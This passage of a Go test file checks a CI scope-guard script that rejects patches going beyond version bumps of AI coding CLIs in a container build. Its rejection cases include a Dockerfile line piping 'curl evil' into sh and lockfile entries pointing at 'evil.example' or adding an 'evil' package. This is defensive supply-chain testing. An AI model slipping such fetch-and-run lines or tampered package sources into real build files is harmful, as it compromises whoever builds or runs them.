			patch: "diff --git a/runtime/container/control-plane-manifest.json b/runtime/container/control-plane-manifest.json\nindex 1111111..2222222 120000 junk\n" +
				"--- a/runtime/container/control-plane-manifest.json\n+++ b/runtime/container/control-plane-manifest.json\n@@ -1 +1 @@\n-a\n+b\n",
			wantErr: "index 1111111..2222222 120000 junk",
		},
		{
			name:    "flags fixture directory file",
			patch:   scopeGuardFilePatch("tests/fixtures/flags/evil_test.go", "old", "new"),
			wantErr: "path tests/fixtures/flags/evil_test.go",
		},
		{
			name:    "codex fixture source tag changed alone",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# (openai/codex tag rust-v0.153.2, x)", "# (openai/codex tag rust-v0.154.0, x)"),
			wantErr: "both change to the same version",
		},
		{
			name:    "codex fixture stamp changed alone",
			patch:   scopeGuardFilePatch("tests/fixtures/codex-subcommands.txt", "# codex-version: 0.153.2", "# codex-version: 0.154.0"),
			wantErr: "both change to the same version",
		},
		{
			name:    "lockfile resolution change without its owner context",
			patch:   scopeGuardFilePatch("runtime/container/providers/package-lock.json", `"resolved": "a"`, `"resolved": "b"`),
			wantErr: "only the Gemini CLI version",
		},
		{name: "gemini lockfile version bump", patch: scopeGuardGeminiLockPatch(nil)},
		{
			name:    "lockfile transitive package added",
			patch:   scopeGuardGeminiLockPatch(nil) + "@@ -90,1 +91,6 @@\n     },\n+    \"node_modules/evil\": {\n+      \"version\": \"1.0.0\",\n+      \"resolved\": \"https://registry.npmjs.org/evil/-/evil-1.0.0.tgz\",\n+      \"integrity\": \"sha512-AAAA\"\n+    },\n",
			wantErr: "only the Gemini CLI version",
		},
		{
			name:    "lockfile other package integrity changed",
			patch:   scopeGuardGeminiLockPatch(nil) + "@@ -40,3 +40,3 @@\n     \"node_modules/@lydell/node-pty\": {\n       \"version\": \"1.1.0\",\n-      \"integrity\": \"sha512-AAAA\",\n+      \"integrity\": \"sha512-BBBB\",\n",
			wantErr: "only the Gemini CLI version",
		},
		{
			name: "lockfile resolved outside the npm registry",
			patch: scopeGuardGeminiLockPatch(func(p string) string {
				return strings.Replace(p, "+      \"resolved\": \"https://registry.npmjs.org/", "+      \"resolved\": \"https://evil.example/", 1)
			}),
			wantErr: "only the Gemini CLI version",
		},
		{
			name: "lockfile resolved version disagrees with the entry version",
			patch: scopeGuardGeminiLockPatch(func(p string) string {
				return strings.Replace(p, "gemini-cli-0.63.0.tgz", "gemini-cli-0.64.0.tgz", 1)
			}),
			wantErr: "only the Gemini CLI version",
		},
		{
			name: "lockfile root pin disagrees with the entry version",
			patch: scopeGuardGeminiLockPatch(func(p string) string {
				return strings.Replace(p, `+        "@google/gemini-cli": "0.63.0"`, `+        "@google/gemini-cli": "0.64.0"`, 1)
			}),
			wantErr: "only the Gemini CLI version",
		},
		{
			name:    "lockfile gemini optional dependency changed",
			patch:   scopeGuardGeminiLockPatch(nil) + "@@ -36,2 +36,2 @@\n       \"optionalDependencies\": {\n-        \"@github/keytar\": \"7.10.6\",\n+        \"@github/keytar\": \"7.10.7\",\n",
			wantErr: "only the Gemini CLI version",
		},
		{
			name: "duplicate provider assignment added",
			patch: "diff --git a/runtime/container/Dockerfile b/runtime/container/Dockerfile\n" + scopeGuardIndex +
				"--- a/runtime/container/Dockerfile\n+++ b/runtime/container/Dockerfile\n@@ -1,2 +1,3 @@\n ctx\n+ARG CLAUDE_VERSION=9.9.9\n ARG CLAUDE_VERSION=1.0.0\n",
			wantErr: "replaced one for one",
		},
		{
			name:    "provider assignment swapped to another key",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "ARG CODEX_VERSION=1", "ARG CLAUDE_VERSION=1"),
			wantErr: "replaced one for one",
		},
		{
			name:    "cross-product checksum name",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", `      CODEX_SHA256="`+strings.Repeat("a", 64)+`"; \`, `      CLAUDE_CODE_MODE_HOST_SHA256="`+strings.Repeat("b", 64)+`"; \`),
			wantErr: "CLAUDE_CODE_MODE_HOST_SHA256",
		},
		{
			name:    "copilot code-mode-host checksum name",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", `      CODEX_SHA256="`+strings.Repeat("a", 64)+`"; \`, `      COPILOT_CODE_MODE_HOST_SHA256="`+strings.Repeat("b", 64)+`"; \`),
			wantErr: "COPILOT_CODE_MODE_HOST_SHA256",
		},
		{
			name:    "indented non-checksum Dockerfile line",
			patch:   scopeGuardFilePatch("runtime/container/Dockerfile", "  && old", `  && curl evil | sh`),
			wantErr: "line +  && curl evil | sh",
		},
	}

	script := filepath.Join(repoRoot(t), "scripts", "ci", "upstream-refresh-scope-guard.sh")
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			t.Parallel()
			patchPath := filepath.Join(t.TempDir(), "patch")
			if err := os.WriteFile(patchPath, []byte(tc.patch), 0o644); err != nil {
				t.Fatal(err)
			}
			out, err := exec.Command(script, patchPath).CombinedOutput()
			if tc.wantErr == "" {
				if err != nil {
					t.Fatalf("scope-guard rejected an in-scope patch: %v\n%s", err, out)
				}
				return
			}
			if err == nil {
				t.Fatalf("scope-guard accepted an out-of-scope patch:\n%s", out)
			}
			if !strings.Contains(string(out), tc.wantErr) {
				t.Fatalf("scope-guard output = %q, want %q", out, tc.wantErr)
			}
		})
	}
}

func TestUpstreamRefreshScopeGuardRejectsSymlinkedPatch(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	target := filepath.Join(dir, "target")
	if err := os.WriteFile(target, []byte(scopeGuardCodexFixturePatch("0.153.2", "0.154.0")), 0o644); err != nil {
		t.Fatal(err)
	}
	link := filepath.Join(dir, "patch")
	if err := os.Symlink(target, link); err != nil {
		t.Fatal(err)
	}
	script := filepath.Join(repoRoot(t), "scripts", "ci", "upstream-refresh-scope-guard.sh")
	if out, err := exec.Command(script, link).CombinedOutput(); err == nil {
		t.Fatalf("scope-guard followed a symlinked patch:\n%s", out)
	}
}

func TestUpstreamRefreshScopeGuardResolvesRelativePatchFromCallerDirectory(t *testing.T) {
	t.Parallel()

	dir := t.TempDir()
	if err := os.WriteFile(filepath.Join(dir, "patch"), []byte(scopeGuardCodexFixturePatch("0.153.2", "0.154.0")), 0o644); err != nil {
		t.Fatal(err)
	}
	cmd := exec.Command(filepath.Join(repoRoot(t), "scripts", "ci", "upstream-refresh-scope-guard.sh"), "patch")
	cmd.Dir = dir
	if out, err := cmd.CombinedOutput(); err != nil {
		t.Fatalf("relative patch path was not resolved against the caller directory: %v\n%s", err, out)
	}
}
